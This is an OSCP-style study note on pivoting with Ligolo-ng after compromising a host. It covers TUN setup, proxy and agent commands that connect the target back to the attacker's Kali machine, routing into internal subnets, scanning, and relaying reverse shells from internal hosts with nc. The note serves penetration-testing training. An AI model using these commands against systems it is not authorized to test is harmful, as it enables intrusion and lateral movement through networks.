# Ligolo-ng

## When

You have a shell on a pivot that can reach an internal subnet, and you need that subnet routable from Kali without `proxychains`.

## Goal

Create a Layer 3 (IP) tunnel through the compromised host, so internal subnets become routable from your machine.

## How it works

Ligolo-ng is not a port forward: it creates a TUN interface on Kali and routes traffic for the internal subnet through the agent running on the target.

```text
Kali (proxy)  ←── TLS ──→  target (agent)  ──→  internal network
```

> Unlike SOCKS proxies, no `proxychains` is needed: `nmap`, `nxc`, `impacket` and browsers work directly against the internal IPs.

## Setup on Kali (once)

```shell
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

> Creates the TUN interface. If it says "File exists", delete it first and repeat:

```shell
sudo ip link delete ligolo
```

## Start the proxy

```shell
./proxy -selfcert
```

```shell
./proxy -selfcert -laddr 0.0.0.0:11601
```

> `-selfcert` generates a temporary certificate. `-laddr` sets the listening address; the default port is 11601.

```shell
./proxy -selfcert -laddr 0.0.0.0:11601 --api-laddr 127.0.0.1:18080
```

> Use `--api-laddr` when port 8080 is already in use.

## Run the agent on the target

**Linux:**

```shell
./agent -connect <kali-ip>:11601 -ignore-cert
```

**Windows:**

```powershell
.\agent.exe -connect <kali-ip>:11601 -ignore-cert
```

> `-ignore-cert` accepts the self-signed certificate. The agent needs no admin rights on Linux; on Windows it does not need admin either, unless you want to bind privileged ports.

## Create the tunnel

In the proxy console:

```text
session
```

> Lists the connected agents. Select one by number.

```text
ifconfig
```

> Shows the interfaces and subnets the agent can reach. Note the internal subnet, e.g. `10.10.10.0/24`.

```text
autoroute
```

> Creates the routes automatically for every subnet the agent sees. The fastest option.

Manual alternative:

```text
tunnel_start --tun ligolo
```

```shell
sudo ip route add <ip-internal-subnet>/24 dev ligolo
```

> Use this when `autoroute` picks up subnets you do not want, or when you need a specific route.

## Verify

```shell
ip route
```

```shell
nmap -Pn -p 445 <ip-internal>
```

> If the internal host answers, the tunnel works. `-Pn` because internal hosts often block ping.

> **Use `-sT` or `--unprivileged` for nmap scans.** The agent runs unprivileged, so it cannot forward raw packets: a SYN scan becomes a `connect()` on the agent. A closed port can therefore look open. `nmap -sT -Pn` or `nmap --unprivileged` avoids the false positives.

## Useful console commands

```text
session              list agents
ifconfig             interfaces and routes of the selected agent
autoroute            add routes for all subnets
tunnel_start --tun ligolo   start the tunnel manually
tunnel_stop          stop the tunnel
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444   forward a port back to Kali
```

> `listener_add` is how you catch a reverse shell from an internal host: the internal host connects to the agent, and the agent forwards to your listener on Kali.

## Reverse shell from an internal host

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
```

```shell
nc -lvnp 4444
```

> Start the listener on Kali first, then the `listener_add`. The internal host connects to `<agent-ip>:4444`.

## Common mistakes

```text
Agent connects but no route      → autoroute not run, or tunnel not started
nmap finds nothing               → forgot -Pn, or wrong subnet
TUN interface missing            → ip tuntap add not run, or deleted after reboot
Port 11601 unreachable           → firewall on the target, or wrong Kali IP
Reverse shell never arrives      → no listener_add, or the internal host cannot reach the agent
```

## Next

| Finding | Go to |
| --- | --- |
| Internal host reachable | scan it, then attack as usual |
| Need a reverse shell | `listener_add` + `nc -lvnp` |
| DC only reachable internally | [[OSCP/TTP/🗄️ Active Directory/Playbook\|AD Playbook]] |
| SSH available instead | [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling\|SSH Tunneling]] |

## Related

- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling|SSH Tunneling]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/HTTP Tunneling/HTTP Tunneling|HTTP Tunneling]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|AD Playbook]]

## References

- https://github.com/nicocha30/ligolo-ng
